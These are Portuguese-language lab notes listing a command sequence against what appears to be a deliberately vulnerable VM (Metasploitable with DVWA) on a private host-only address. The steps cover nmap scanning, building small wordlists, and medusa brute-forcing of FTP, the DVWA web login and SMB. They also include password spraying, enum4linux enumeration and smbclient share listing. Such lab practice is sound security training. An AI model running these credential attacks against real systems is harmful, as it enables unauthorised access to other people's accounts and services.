### SEQUÊNCIA DE COMANDOS - IP DA MÁQUINA VIRTUAL: 192.168.56.101/24





ping -c 5 192.168.56.101



nmap -sV -p 21,22,80,445,139 192.168.56.101



ftp 192.168.56.101



echo -e "user\\nmsfadmin\\nadmin\\nroot" > users.txt

echo -e "123456\\npassword\\nqwerty\\nmsfadmin" > pass.txt



medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6



ftp 192.168.56.101



**medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \\ -m PAGE '/dvwa/login.php' \\ -m FORM:'username=^USER^\&password=^PASS^\&Login=Login' \\ -m 'FAIL=Login failed' -t 6**



enum4linux -a 192.168.56.101 | tee enum4\_output.txt



less enum4\_output.txt



echo -e "user\\nmsfadmin\\nservice" > smb\_users.txt

echo -e "password\\n123456\\nWelcome123\\nmsfadmin" > senhas\_spray.txt



**medusa -h 192.168.56.101 -U smb\_users.txt -P senhas\_spray.txt -M smbnt -t 2 -T 50**



smbclient -L //192.168.56.101 -U msfadmin

(e digito a senha do username msfadmin)

